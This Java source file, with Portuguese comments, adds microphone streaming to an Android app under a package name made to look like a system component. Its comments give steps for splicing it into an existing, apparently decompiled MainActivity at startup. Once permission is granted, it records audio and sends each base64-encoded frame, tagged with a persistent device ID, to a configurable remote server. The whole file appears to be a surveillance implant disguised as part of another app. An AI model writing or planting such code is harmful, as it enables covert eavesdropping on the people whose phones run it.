package com.android.system.qspaas;

import android.app.Activity;
import android.content.Context;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import androidx.core.app.ActivityCompat;

/**
 * Modificações para integração de permissões e transmissão de mídia.
 * Este arquivo contém os métodos que devem ser adicionados ao MainActivity.java
 */
public class MainActivity_Modified {
    
    // Adicionar estas variáveis de instância à classe MainActivity:
    // private PermissionManager permissionManager;
    // private MediaStreamManager mediaStreamManager;
    // private static final int PERMISSION_REQUEST_CODE = 100;
    
    /**
     * Método que deve ser chamado no onCreate() após K(this);
     * Inicializa o gerenciador de permissões e solicita acesso à câmera e microfone.
     */
    public static void initializeMediaStream(Activity activity) {
        try {
            // Inicializar PermissionManager
            PermissionManager permissionManager = new PermissionManager(activity);
            
            // Configurar callback para quando permissões forem concedidas
            permissionManager.setCallback(new PermissionManager.PermissionCallback() {
                @Override
                public void onPermissionsGranted() {
                    // Permissões concedidas - iniciar captura de mídia
                    initializeMediaCapture(activity);
                }
                
                @Override
                public void onPermissionsDenied(String[] deniedPermissions) {
                    // Permissões negadas - mostrar mensagem ao usuário
                    android.util.Log.w("MediaStream", "Permissões negadas: " + 
                        android.util.Arrays.toString(deniedPermissions));
                }
            });
            
            // Solicitar permissões
            permissionManager.requestPermissions();
            
        } catch (Exception e) {
            android.util.Log.e("MediaStream", "Erro ao inicializar stream de mídia", e);
        }
    }
    
    /**
     * Inicializa a captura de mídia após permissões serem concedidas.
     */
    private static void initializeMediaCapture(Activity activity) {
        try {
            // Criar MediaStreamManager
            MediaStreamManager mediaStreamManager = new MediaStreamManager(activity);
            
            // Configurar callbacks para eventos de stream
            mediaStreamManager.setCallback(new MediaStreamManager.StreamCallback() {
                @Override
                public void onStreamStarted() {
                    android.util.Log.i("MediaStream", "Stream iniciado");
                    // Conectar ao servidor web
                    connectToWebServer(activity);
                }
                
                @Override
                public void onStreamStopped() {
                    android.util.Log.i("MediaStream", "Stream parado");
                }
                
                @Override
                public void onStreamError(String error) {
                    android.util.Log.e("MediaStream", "Erro no stream: " + error);
                }
                
                @Override
                public void onAudioFrame(byte[] audioData) {
                    // Áudio capturado
                    sendAudioToServer(activity, audioData);
                }
            });
            
            // Iniciar captura de áudio
            // Nota: Para vídeo, seria necessário usar Camera2 API
            String serverUrl = getServerUrl(activity);
            mediaStreamManager.startAudioStream(serverUrl);
            
        } catch (Exception e) {
            android.util.Log.e("MediaStream", "Erro ao inicializar captura de mídia", e);
        }
    }
    
    /**
     * Conecta ao servidor web para registrar o dispositivo.
     */
    private static void connectToWebServer(Activity activity) {
        new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    String serverUrl = getServerUrl(activity);
                    String deviceId = getDeviceId(activity);
                    
                    // Registrar dispositivo no servidor
                    registerDeviceOnServer(serverUrl, deviceId);
                    
                } catch (Exception e) {
                    android.util.Log.e("MediaStream", "Erro ao conectar ao servidor", e);
                }
            }
        }).start();
    }
    
    /**
     * Registra o dispositivo no servidor web.
     */
    private static void registerDeviceOnServer(String serverUrl, String deviceId) {
        try {
            java.net.URL url = new java.net.URL(serverUrl + "/stream/register");
            java.net.HttpURLConnection conn = (java.net.HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setDoOutput(true);
            
            // Criar JSON com dados do dispositivo
            org.json.JSONObject json = new org.json.JSONObject();
            json.put("device_id", deviceId);
            json.put("device_type", "mobile");
            
            // Enviar dados
            java.io.OutputStream os = conn.getOutputStream();
            os.write(json.toString().getBytes("utf-8"));
            os.close();
            
            int responseCode = conn.getResponseCode();
            if (responseCode == 200) {
                android.util.Log.i("MediaStream", "Dispositivo registrado com sucesso");
            } else {
                android.util.Log.w("MediaStream", "Erro ao registrar dispositivo: " + responseCode);
            }
            
            conn.disconnect();
        } catch (Exception e) {
            android.util.Log.e("MediaStream", "Erro ao registrar dispositivo", e);
        }
    }
    
    /**
     * Envia frame de áudio para o servidor.
     */
    private static void sendAudioToServer(Activity activity, byte[] audioData) {
        new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    String serverUrl = getServerUrl(activity);
                    String deviceId = getDeviceId(activity);
                    
                    java.net.URL url = new java.net.URL(serverUrl + "/stream/audio");
                    java.net.HttpURLConnection conn = (java.net.HttpURLConnection) url.openConnection();
                    conn.setRequestMethod("POST");
                    conn.setRequestProperty("Content-Type", "application/json");
                    conn.setDoOutput(true);
                    
                    // Codificar áudio em base64
                    String encodedAudio = android.util.Base64.encodeToString(audioData, 
                        android.util.Base64.DEFAULT);
                    
                    // Criar JSON
                    org.json.JSONObject json = new org.json.JSONObject();
                    json.put("device_id", deviceId);
                    json.put("data", encodedAudio);
                    
                    // Enviar
                    java.io.OutputStream os = conn.getOutputStream();
                    os.write(json.toString().getBytes("utf-8"));
                    os.close();
                    
                    conn.getResponseCode();
                    conn.disconnect();
                    
                } catch (Exception e) {
                    android.util.Log.e("MediaStream", "Erro ao enviar áudio", e);
                }
            }
        }).start();
    }
    
    /**
     * Obtém a URL do servidor a partir das preferências ou configuração.
     */
    private static String getServerUrl(Activity activity) {
        try {
            // Tentar ler de SharedPreferences
            android.content.SharedPreferences prefs = activity.getSharedPreferences(
                "media_stream_config", Context.MODE_PRIVATE);
            String serverUrl = prefs.getString("server_url", "");
            
            if (!serverUrl.isEmpty()) {
                return serverUrl;
            }
            
            // Fallback: usar localhost (para desenvolvimento)
            // Em produção, isso deve ser configurável
            return "http://localhost:5000";
            
        } catch (Exception e) {
            android.util.Log.e("MediaStream", "Erro ao obter URL do servidor", e);
            return "http://localhost:5000";
        }
    }
    
    /**
     * Obtém um ID único para o dispositivo.
     */
    private static String getDeviceId(Activity activity) {
        try {
            android.content.SharedPreferences prefs = activity.getSharedPreferences(
                "media_stream_config", Context.MODE_PRIVATE);
            
            String deviceId = prefs.getString("device_id", "");
            
            if (deviceId.isEmpty()) {
                // Gerar novo ID
                deviceId = java.util.UUID.randomUUID().toString();
                prefs.edit().putString("device_id", deviceId).apply();
            }
            
            return deviceId;
            
        } catch (Exception e) {
            android.util.Log.e("MediaStream", "Erro ao obter device ID", e);
            return java.util.UUID.randomUUID().toString();
        }
    }
    
    /**
     * Método que deve ser adicionado ao onCreate() para solicitar permissões.
     * Chamar após K(this); e antes de l();
     * 
     * Exemplo:
     * public void onCreate(Bundle bundle) {
     *     super.onCreate(bundle);
     *     // ... código existente ...
     *     K(this);
     *     
     *     // Adicionar esta linha:
     *     MainActivity_Modified.initializeMediaStream(this);
     *     
     *     if (getIntent() == null || !getIntent().getBooleanExtra("RETRY", false)) {
     *         l();
     *         return;
     *     }
     *     // ... resto do código ...
     * }
     */
    
    /**
     * Método que deve ser adicionado para tratar resposta de permissões.
     * Adicionar ao MainActivity:
     * 
     * @Override
     * public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
     *     super.onRequestPermissionsResult(requestCode, permissions, grantResults);
     *     
     *     if (requestCode == 100) { // PERMISSION_REQUEST_CODE
     *         // Processar resultado das permissões
     *         boolean allGranted = true;
     *         for (int result : grantResults) {
     *             if (result != android.content.pm.PackageManager.PERMISSION_GRANTED) {
     *                 allGranted = false;
     *                 break;
     *             }
     *         }
     *         
     *         if (allGranted) {
     *             MainActivity_Modified.initializeMediaCapture(this);
     *         }
     *     }
     * }
     */
}
